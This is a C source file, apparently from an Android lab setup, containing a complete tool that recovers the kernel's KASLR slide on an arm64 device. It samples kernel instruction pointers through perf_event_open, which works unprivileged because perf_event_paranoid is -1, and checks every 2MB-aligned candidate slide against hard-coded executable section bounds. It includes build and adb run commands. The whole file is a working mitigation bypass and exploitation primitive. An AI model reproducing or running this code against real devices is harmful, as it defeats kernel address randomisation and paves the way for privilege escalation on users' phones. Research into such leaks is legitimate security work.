/* perf-based KASLR slide finder for the z3q (android-lab).
 *
 * perf_event_paranoid is -1 on this build, so an unprivileged process can
 * sample kernel PCs (exclude_user=1). Every sample is a kernel text
 * address = KIMAGE_TEXT_BASE + slide + section_offset, and the slide is
 * 2MB-aligned, so intersecting the "sample must fall inside an executable
 * image section" constraint over all samples pins the slide exactly.
 *
 * Build: aarch64-linux-android35-clang -O2 -o perf_slide perf_slide.c
 * Run:   adb shell /data/local/tmp/perf_slide
 */
#define _GNU_SOURCE
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <stdint.h>
#include <errno.h>
#include <fcntl.h>
#include <time.h>
#include <sys/socket.h>

#define LINK 0xffffff8008080000ULL      /* _text (kallsyms) */
/* Executable bounds from the vmlinux symbol table: _stext.._etext.
 * (.kernel's ELF SHF_EXECINSTR flag covers rodata too, so it is useless
 * as a constraint; _etext == __start_rodata == 0x1980000.) */
#define EXEC1_LO 0x0ULL
#define EXEC1_HI 0x1980000ULL
#define EXEC2_LO 0x2580000ULL           /* .init.text (_sinittext.._einittext) */
#define EXEC2_HI 0x260f530ULL
#define MAX_SAMPLES 4096

static int in_exec(uint64_t off)
{
    return (off >= EXEC1_LO && off < EXEC1_HI) ||
           (off >= EXEC2_LO && off < EXEC2_HI);
}

int main(void)
{
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof(attr);
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 20000;         /* ~50k samples/s */
    attr.sample_type = PERF_SAMPLE_IP;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    attr.disabled = 0;
    /* pid=0: per-task sampling of our own kernel time (pid=-1 is EACCES
     * here even with perf_event_paranoid=-1). */
    int fd = syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) {
        printf("perf_event_open errno=%d\n", errno);
        return 1;
    }
    long pg = sysconf(_SC_PAGESIZE);
    void *buf = mmap(NULL, pg * 9, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (buf == MAP_FAILED) {
        printf("mmap errno=%d\n", errno);
        return 1;
    }
    /* Diverse kernel work: the feasible-slide window is
     * exec_span - (max_ip - min_ip), so the samples must span as much of
     * the image as possible (core syscalls, VFS, net, mm, timers). */
    volatile unsigned long x = 0;
    char path[64];
    for (int i = 0; i < 20000; i++) {
        syscall(__NR_getpid);
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        snprintf(path, sizeof(path), "/proc/self/stat");
        int f = open(path, O_RDONLY);
        if (f >= 0) { char b[256]; if (read(f, b, sizeof(b)) > 0) x += b[0]; close(f); }
        void *p = mmap(NULL, 65536, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p != MAP_FAILED) { ((char *)p)[0] = (char)i; munmap(p, 65536); }
        int sk = socket(AF_INET, SOCK_DGRAM, 0);
        if (sk >= 0) close(sk);
        if (i % 64 == 0) usleep(1000);
    }
    struct perf_event_mmap_page *meta = buf;
    char *data = (char *)buf + pg;
    uint64_t head = meta->data_head, tail = 0;
    uint64_t ips[MAX_SAMPLES];
    int n = 0;
    while (tail < head && n < MAX_SAMPLES) {
        struct perf_event_header *h = (void *)(data + (tail % (pg * 8)));
        if (h->size == 0 || tail + h->size > head)
            break;
        if (h->type == PERF_RECORD_SAMPLE)
            ips[n++] = *(uint64_t *)((char *)h + sizeof(*h));
        tail += h->size;
    }
    printf("samples=%d\n", n);
    if (n < 16) {
        printf("too few samples\n");
        return 1;
    }
    int found = 0;
    uint64_t best = 0;
    /* feasible slides: base = LINK - 0x80000 + s, 2MB aligned */
    for (int64_t s = -0x8000000LL; s < 0x30000000LL; s += 0x200000LL) {
        int ok = 1;
        for (int i = 0; i < n; i++) {
            uint64_t off = ips[i] - (LINK + (uint64_t)s);
            if (!in_exec(off)) {
                ok = 0;
                break;
            }
        }
        if (ok) {
            printf("feasible slide=%016llx base=%016llx\n",
                   (unsigned long long)s, (unsigned long long)(LINK + s));
            best = (uint64_t)s;
            found++;
        }
    }
    printf("found=%d slide=%016llx\n", found, (unsigned long long)best);
    return found == 1 ? 0 : 1;
}
